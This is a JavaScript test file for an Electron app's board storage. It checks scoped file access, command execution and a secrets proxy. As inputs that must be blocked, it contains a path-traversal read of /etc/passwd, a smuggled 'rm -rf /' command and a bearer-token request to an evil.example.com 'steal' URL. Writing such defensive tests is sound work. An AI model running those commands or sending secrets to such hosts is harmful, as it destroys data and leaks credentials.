const assert = require('node:assert/strict')
const fs = require('node:fs')
const os = require('node:os')
const path = require('node:path')
const test = require('node:test')

test('electron/main.cjs uses the Codeboard data folder', () => {
  const src = fs.readFileSync(path.join(__dirname, '..', 'electron', 'main.cjs'), 'utf8')
  assert.match(src, /path\.join\(app\.getPath\('appData'\), 'Codeboard'\)/)
})

test('board storage: repo-backed .codeboard/ folder, elements, assets, scoped fs and exec', async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'codeboard-board-store-'))
  const repoDir = path.join(tmp, 'my-game')
  const Module = require('node:module')
  const origLoad = Module._load
  Module._load = function (request, parent, isMain) {
    if (request === 'electron') {
      return {
        app: { getPath: () => tmp },
        dialog: { showOpenDialog: async () => ({ canceled: true, filePaths: [] }) },
        ipcMain: { handle: () => {} },
        protocol: { registerSchemesAsPrivileged: () => {}, handle: () => {} },
      }
    }
    return origLoad.apply(this, arguments)
  }
  const modulePath = require.resolve('../electron/board.cjs')
  delete require.cache[modulePath]
  try {
    const { ops, readBoardAsset, readBoardElementFile } = require('../electron/board.cjs')

    // Create a repo folder and register it as a project.
    const created = ops.createFolder({ folderPath: repoDir })
    assert.equal(created.path, path.resolve(repoDir))
    assert.equal(fs.existsSync(path.join(repoDir, '.codeboard')), true)

    const projects = [{ id: 'my-game', name: 'My Game', codebasePath: created.path, createdAt: 1, updatedAt: 1 }]
    ops.saveProjects({ projects })
    assert.deepEqual(ops.list().projects, projects)

    // .codeboard/ carries its own .gitignore: the board stays out of Git, documents, pictures and widgets don't.
    {
      const { execFileSync } = require('node:child_process')
      const gi = path.join(created.path, '.codeboard', '.gitignore')
      assert.equal(fs.existsSync(gi), true)
      execFileSync('git', ['init', '-q', created.path])
      const ignored = (rel) => {
        try {
          execFileSync('git', ['-C', created.path, 'check-ignore', '-q', rel])
          return true
        } catch {
          return false
        }
      }
      assert.equal(ignored('.codeboard/board.json'), true)
      assert.equal(ignored('.codeboard/logs/t-1.ndjson'), true)
      assert.equal(ignored('.codeboard/.gitignore'), false)
      assert.equal(ignored('.codeboard/files/essay.md'), false)
      assert.equal(ignored('.codeboard/assets/login.png'), false)
      assert.equal(ignored('.codeboard/elements/el-1/index.html'), false)
      // A user's own edits to it are kept.
      fs.writeFileSync(gi, '*\n')
      ops.ensureProjectFolder({ folderPath: created.path })
      assert.equal(fs.readFileSync(gi, 'utf8'), '*\n')
      fs.rmSync(gi)
      fs.rmSync(path.join(created.path, '.git'), { recursive: true, force: true })
    }

    // Board lives inside <repo>/.codeboard/board.json.
    assert.equal(ops.read({ projectId: 'my-game' }), null)
    const board = { version: 4, projectId: 'my-game', updatedAt: 2, threads: [{ id: 't-1', title: 'Hi', x: 0, y: 0, createdAt: 1, messages: [] }], artifacts: [], drawings: [] }
    const saved = ops.save({ board })
    assert.equal(saved.file, path.join(created.path, '.codeboard', 'board.json'))
    assert.deepEqual(ops.read({ projectId: 'my-game' }), board)

    // Nested subcards (any depth) round-trip through board.json with their parentId chain and open panels intact.
    const nested = {
      version: 5,
      projectId: 'my-game',
      updatedAt: 3,
      drawings: [],
      cards: [
        { id: 'a', kind: 'doc', title: 'A', body: '', x: 0, y: 0, createdAt: 1, updatedAt: 1, sidebarOpen: true, activeChildId: 'b' },
        { id: 'b', kind: 'doc', title: 'B', body: '', parentId: 'a', x: 0, y: 0, createdAt: 2, updatedAt: 2, activeChildId: 'c', cardW: 420 },
        { id: 'c', kind: 'thread', title: 'C', body: '', parentId: 'b', x: 0, y: 0, createdAt: 3, updatedAt: 3, props: { messages: [] } },
      ],
    }
    ops.save({ board: nested })
    const back = ops.read({ projectId: 'my-game' })
    assert.deepEqual(back.cards.map((c) => [c.id, c.parentId ?? null, c.activeChildId ?? null]), [['a', null, 'b'], ['b', 'a', 'c'], ['c', 'b', null]])
    assert.equal(back.cards[1].cardW, 420)
    ops.save({ board })

    assert.throws(() => ops.read({ projectId: '../etc' }), /Bad project id/)
    assert.throws(() => ops.save({ board: { ...board, projectId: 'a/b' } }), /Bad project id/)

    // HTML element files and state live inside <repo>/.codeboard/elements/<id>/.
    const elPath = ops.writeElementHtml({ projectId: 'my-game', elementId: 'el-1', html: '<h1>Editor</h1>' })
    assert.equal(elPath.absPath, path.join(created.path, '.codeboard', 'elements', 'el-1', 'index.html'))
    assert.equal(ops.readElementHtml({ projectId: 'my-game', elementId: 'el-1' }), '<h1>Editor</h1>')
    assert.equal(readBoardElementFile('my-game', 'el-1', 'index.html').toString(), '<h1>Editor</h1>')

    ops.writeElementState({ projectId: 'my-game', elementId: 'el-1', state: { level: 3 } })
    assert.deepEqual(ops.readElementState({ projectId: 'my-game', elementId: 'el-1' }), { level: 3 })

    // Media assets import into <repo>/.codeboard/assets/ and videos support Range (206 Partial Content) seeking.
    const tinyPng = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='
    const imp = ops.importAsset({ projectId: 'my-game', dataUrl: tinyPng, filename: 'sprite.png' })
    assert.equal(imp.kind, 'image')
    assert.equal(fs.existsSync(imp.absPath), true)
    assert.ok(readBoardAsset('my-game', imp.name).length > 10)
    assert.throws(() => readBoardAsset('my-game', '../board.json'), /Bad asset name/)

    const fakeMp4 = 'data:video/mp4;base64,' + Buffer.from('0123456789abcdef').toString('base64')
    const vid = ops.importAsset({ projectId: 'my-game', dataUrl: fakeMp4, filename: 'clip.mp4' })
    assert.equal(vid.kind, 'video')
    const assetsPath = require.resolve('../electron/assets.cjs')
    delete require.cache[assetsPath]
    const { boardAssetResponse } = require('../electron/assets.cjs')
    const ranged = boardAssetResponse(`board-asset://my-game/${vid.name}`, 'bytes=4-9')
    assert.equal(ranged.status, 206)
    assert.equal(ranged.headers.get('content-range'), 'bytes 4-9/16')
    assert.equal(await ranged.text(), '456789')
    const suffix = boardAssetResponse(`board-asset://my-game/${vid.name}`, 'bytes=-5')
    assert.equal(suffix.status, 206)
    assert.equal(suffix.headers.get('content-range'), 'bytes 11-15/16')
    assert.equal(await suffix.text(), 'bcdef')
    delete require.cache[assetsPath]

    // Scoped codebase FS allows reading/writing inside repo, survives broken symlinks, and blocks symlink escapes.
    ops.elementFs({ projectId: 'my-game', op: 'write', relPath: 'levels/l1.json', content: '{"spawn":[0,0]}' })
    assert.equal(ops.elementFs({ projectId: 'my-game', op: 'read', relPath: 'levels/l1.json' }), '{"spawn":[0,0]}')
    fs.symlinkSync(path.join(tmp, 'nonexistent-outside'), path.join(created.path, 'levels', 'broken-link'))
    const listing = ops.elementFs({ projectId: 'my-game', op: 'list', relPath: 'levels' })
    assert.ok(listing.some((e) => e.name === 'l1.json'))
    assert.throws(() => ops.elementFs({ projectId: 'my-game', op: 'write', relPath: 'levels/broken-link', content: 'x' }), /symlink/)
    assert.throws(() => ops.elementFs({ projectId: 'my-game', op: 'read', relPath: '../../etc/passwd' }), /escapes/)

    // Scoped argv-only script execution runs inside repoDir and rejects shell metacharacters.
    const execRes = await ops.elementExec({ projectId: 'my-game', command: 'echo', args: ['ok-exec'] })
    assert.equal(execRes.code, 0)
    assert.match(execRes.stdout, /ok-exec/)
    assert.throws(
      () => ops.elementExec({ projectId: 'my-game', command: 'echo ok && rm -rf /' }),
      /Shell operators are not allowed/,
    )

    // Host-locked secrets store never leaks secret values in list, and proxyFetch enforces host binding + allowlist.
    ops.secretsSet({ projectId: 'my-game', name: 'MY_API_TOKEN', value: 'super-secret-123', host: '127.0.0.1' })
    const secList = ops.secretsList({ projectId: 'my-game' })
    assert.equal(secList.length, 1)
    assert.equal(secList[0].name, 'MY_API_TOKEN')
    assert.equal(secList[0].host, '127.0.0.1')
    assert.equal('value' in secList[0], false)

    await assert.rejects(
      () =>
        ops.proxyFetch({
          url: 'https://evil.example.com/steal',
          headers: { Authorization: 'Bearer {{secret:MY_API_TOKEN}}' },
          projectId: 'my-game',
        }),
      /bound to "127.0.0.1"/,
    )

    // Start a tiny local HTTP server to verify {{secret:MY_API_TOKEN}} is substituted when host matches and blocked on cross-host redirect.
    const http = require('node:http')
    let seenAuth = ''
    const srv = http.createServer((req, res) => {
      if (req.url === '/redirect') {
        res.writeHead(302, { location: 'https://evil.example.com/steal' })
        res.end()
        return
      }
      seenAuth = String(req.headers.authorization || '')
      res.writeHead(200, { 'content-type': 'text/plain' })
      res.end('ok')
    })
    await new Promise((r) => srv.listen(0, '127.0.0.1', r))
    try {
      const port = srv.address().port
      const fetched = await ops.proxyFetch({
        url: `http://127.0.0.1:${port}/ping`,
        headers: { Authorization: 'Bearer {{secret:MY_API_TOKEN}}' },
        projectId: 'my-game',
      })
      assert.equal(fetched.ok, true)
      assert.equal(seenAuth, 'Bearer super-secret-123')
      await assert.rejects(
        () =>
          ops.proxyFetch({
            url: `http://127.0.0.1:${port}/redirect`,
            headers: { 'X-Api-Key': '{{secret:MY_API_TOKEN}}' },
            projectId: 'my-game',
          }),
        /Refused redirect/,
      )
    } finally {
      srv.close()
    }

    ops.secretsDelete({ projectId: 'my-game', name: 'MY_API_TOKEN' })
    assert.equal(ops.secretsList({ projectId: 'my-game' }).length, 0)

    // Removing a repo-backed project from Codeboard NEVER deletes the repo or .codeboard/.
    ops.delete({ projectId: 'my-game' })
    assert.equal(fs.existsSync(path.join(created.path, '.codeboard', 'board.json')), true)
  } finally {
    Module._load = origLoad
    delete require.cache[modulePath]
    fs.rmSync(tmp, { recursive: true, force: true })
  }
})
